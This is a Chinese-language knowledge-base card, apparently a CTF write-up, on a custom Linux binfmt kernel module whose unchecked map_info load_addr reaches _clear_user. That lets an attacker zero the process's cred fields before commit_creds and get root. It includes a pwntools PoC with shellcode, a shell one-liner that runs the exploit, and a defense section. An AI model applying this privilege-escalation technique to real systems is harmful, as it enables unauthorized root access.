---
id: binary-pwn-kernel-binfmt-clear-user-cred-zero-write-lpe
title: 自定义 binfmt 内核模块未校验 map_info：type=1 的 load_addr 直接传给 _clear_user 零写内核内存，把 bprm->cred 清零后在 commit_creds 前完成提权
type: scenario
domain: binary
path: binary/pwn/kernel
technique: kernel-binfmt-map-info-clear-user-cred-zero-write
tags:
- kernel
- pwn
- linux
- binfmt
- clear_user
- cred
- commit_creds
- arbitrary-zero-write
- lpe
- qemu
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-17'
updated: '2026-12-17'
verification:
  verified_by: V1341
  verified_at: '2026-12-17T02:46:28+08:00'
  notes: 已对照原文全文核对（原文无图片）：load_p4_binary 反编译、type=1 的 map_info 循环、load_addr&8 走 _clear_user、install_exec_creds/commit_creds 时机、bprm->cred 偏移 0xe0 的 gdb 反汇编、EXP 的 payload 字段（0x18/0x400048/0x400000|7/0x1000/(addr|8)+0x10/0x48）与 shellcraft 均与原文一致；原文未写受影响版本，未设置
url: /docs/binary/pwn/kernel/binary-pwn-kernel-binfmt-clear-user-cred-zero-write-lpe/
draft: false
kb_aliases:
- binfmt 内核模块 _clear_user 任意零写
- binfmt load_binary clear_user cred
- binfmt load_binary cred 清零提权
- linux_binprm cred clear_user
- 内核自定义可执行格式 pwn
---

## 一句话结论

一道自定义 binfmt 内核模块题：模块注册自定义 binfmt（`register_binfmt`），`load_p4_binary(struct linux_binprm *bprm)` 解析文件头里的 `type=1` + `map_info` 数组，对每项调用 `vm_mmap` / `_clear_user(load_addr, length)`，**`load_addr`/`length` 完全来自攻击者构造的「可执行文件」且没有任何地址/范围校验**；`load_addr` 的 bit3 置位即走 `_clear_user` 分支。利用时机刚好在 `install_exec_creds(bprm)` → `commit_creds(bprm->cred)` 之前：把 `load_addr` 设为 `(cred_addr|8)+0x10`、`length=0x48`，`_clear_user` 把 cred 的 uid/euid 等权限字段清零，随后 `commit_creds` 把这份被改过的 cred 装到当前线程，`start_thread` 跳到 entry 处的 shellcode 时已是 root。

## 原理

- **模块注册的二进制格式**（`bprm` 头部从 `bprm+0x48` 开始，`__randomize_layout` 下 `buf` 不在结构体开头）：
  - `+0x00` 两个字节 `"P4"`（与内置 `fmt_header` 比较，2 字节）
  - `+0x02` version（必须为 0）
  - `+0x03` type（0/1，>1 返回 -EINVAL）
  - `+0x04` u32 map_info_num（代码里也叫 map_time）
  - `+0x08` u64 map_info_offset（相对 `bprm+0x48` 的偏移）
  - `+0x10` u64 entry
  - `map_info`（0x18 字节/项）：`load_addr`（+0）、`length`（+8）、`offset`（+0x10）
- **加载流程**（`load_p4_binary`）：比较头部 → `flush_old_exec(bprm)`（清空旧 mm）→ 按 type 处理：type=1 时循环 `map_info_num` 项，每项：
  - `v18 = load_addr & 7`（prot）、`v19 = load_addr & ~0xFFF`（页对齐）；
  - `load_addr & 8` 为 0：`vm_mmap(bprm->file, v19, length, v18, 2LL, offset)` 正常映射（flags=2 = MAP_PRIVATE）；
  - `load_addr & 8` 非 0：`vm_mmap(0, v19, length, prot, 2, offset)` + `printk("clear_user(addr=0x%llx, ...)")` + `_clear_user(load_addr, length)`——**注意 `_clear_user` 拿到的是未页对齐的原始 `load_addr`**。
  - 之后 `install_exec_creds(bprm)`（`commit_creds(bprm->cred)`）、`set_binfmt`、`setup_arg_pages`、`finalize_exec`、`start_thread(entry)`。
- **为什么是任意内核零写**：`_clear_user(addr, n)` 是内核里「向用户地址 clear」的例程，这里 `addr` 来自 binfmt 文件、在 `flush_old_exec` 后的内核上下文里被调用且没有任何 `access_ok`/范围检查，传内核地址即可把该区间清零。`printk` 还会把 `load_addr/length/offset/prot` 打到 dmesg（也成了泄漏洞口）。
- **为什么能提权**：`install_exec_creds` 里 `commit_creds(bprm->cred)` 才真正把新凭据装到当前线程；在此之前 cred 内存可被 `_clear_user` 改。把 `(cred_addr|8)+0x10`（= cred+0x18 附近）起 0x48 字节清零，覆盖 uid/gid/euid 等字段与 capability 字段；`commit_creds` 之后 `start_thread` 跳 entry 执行 shellcode，此时 uid/euid=0 即 root。（各内核 cred 字段偏移不同——本内核 [cred+0x18, cred+0x60) 需 gdb dump 确认。）
- **完整 payload 布局**（原来文 EXp）：
  - `map_info[0]`：`load_addr=0x400000|7`（prot=7=rwx，映射代码页）、`length=0x1000`、`offset=0`；
  - `map_info[1]`：`load_addr=(cred|8)+0x10`、`length=0x48`、`offset=0`（触发 `_clear_user` 清零 cred）；
  - `entry=0x400048`，紧跟两个 map_info 之后（0x18 头 + 2×0x18 = 0x48）就是 `shellcraft.amd64.sh()`。

## 触发条件

- 内核加载了以 binfmt 形式注册的自定义二进制格式模块（`register_binfmt`），其 `load_binary` 里对文件头中的地址/长度不做校验（如直接 `vm_mmap` / `_clear_user`）。
- 攻击者能以普通用户身份执行自己的可执行文件（把恶意 payload 写到 `/tmp`，chmod +x 后执行）。
- 能拿到当前进程 `bprm->cred` 的地址（同题可经 printk 泄露，见关联卡）或可爆破。

## 利用步骤

1. 解包 `initramfs.cpio.gz`（`gunzip` + `cpio -idmv`），看 `/init` 的 `insmod <模块>.ko`、`su pwn`；用 IDA/Ghidra 读 `.ko`：找 `register_binfmt` / `load_*_binary`，把 `struct linux_binprm` 的头部偏移（0x48）和 `map_info` 布局（0x18）记下来。
2. 找到 type=1 分支里 `_clear_user(load_addr, length)` 的调用点：确认 `load_addr & 8` 走 clear 分支、`prot = load_addr & 7`、`clear_user` 使用原始 `load_addr`。
3. gdb 观察 cred：在 `install_exec_creds` / `load_p4_binary+175` 下断，反汇编看 `mov rdi, [rbx+0xe0]; call commit_creds` 得 `bprm->cred` 偏移 0xe0；dump cred 确认 uid/euid 等字段位置（本内核落在 [cred+0x18, cred+0x60)）。
4. 泄露 cred 地址（见 `binary-pwn-kernel-binfmt-map-info-offset-bprm-cred-leak-cycle`；或直接用已知的 cred 地址）。
5. 构造 payload：`"P4" + version 0 + type 1 + map_info_num 2 + map_info_offset 0x18 + entry 0x400048` + `map_info[0]`(映射 0x400000 rwx) + `map_info[1]`((cred|8)+0x10, 0x48, 0) + shellcode；base64 写入 guest `/tmp/exp`、chmod +x、运行。
6. 成功后 shellcode（`shellcraft.amd64.sh()`）拿到 root shell，`cat /flag`。

## PoC

```python
from pwn import *

def get_payload(addr):
    payload = "P4"
    payload += p8(0)                  # version
    payload += p8(1)                  # type=1 -> map_info 数组
    payload += p32(2)                 # map_info_num
    payload += p64(0x18)              # map_info_offset（紧跟 0x18 字节头）
    payload += p64(0x400048)          # entry（0x18 头 + 2*0x18 之后）
    payload += p64(0x400000 | 7)      # map[0]: load_addr, prot=7 (rwx)
    payload += p64(0x1000)            #        length
    payload += p64(0)                 #        offset
    payload += p64((addr | 8) + 0x10) # map[1]: bit3=1 -> clear 分支；cred+0x18
    payload += p64(0x48)              #        length: 清 uid/euid..cap
    payload += p64(0)
    payload += asm(shellcraft.amd64.sh(), arch="amd64")
    return payload.encode("base64").strip()
```

```bash
# guest 内（普通用户）：
echo -n "<base64 payload>" | base64 -d > /tmp/exp; chmod +x /tmp/exp; /tmp/exp
```

## 变体与关联

- 同一模块的 cred 地址泄露 + 地址循环爆破：[[binary-pwn-kernel-binfmt-map-info-offset-bprm-cred-leak-cycle]]
- 相似「零写 cred 提权」：[[binary-pwn-kernel-cve-2017-5123-waitid-missing-access-ok-zero-write-cred]]（waitid 缺 access_ok 的零写）
- 内核 QEMU/GDB 调试环境：[[binary-pwn-kernel-qemu-initramfs-gdb-workflow]]
- 变体：其他 binfmt/loader 类自定义格式（elf 解析、脚本解释器）同样要对 header 里的 offset/addr/length 做校验；把 `_clear_user` 换成 `copy_from_user`/`vm_mmap` 等则对应任意写/任意映射原语。
- 若不能开 `nokaslr`：需先 leak cred 地址再写（就是本链）。

## 检测与防御

- 内核模块/自定义 binfmt 开发：`load_binary` 里所有来自文件头的地址/长度必须校验在用户空间范围（`access_ok`）、页对齐并做溢出检查；不要让 `_clear_user`/`copy_*_user` 接受任意内核地址。
- 检测：注册非标准 `binfmt` 的模块、`load_binary` 中调用 `_clear_user(vm_mmap)` 且参数来自文件、dmesg 出现 `clear_user(addr=0x...)` 之类日志。
- 题目/实验：`nokaslr` 关 KASLR 便于调试；生产内核开 KASLR/SMEP/SMAP，限制模块加载。
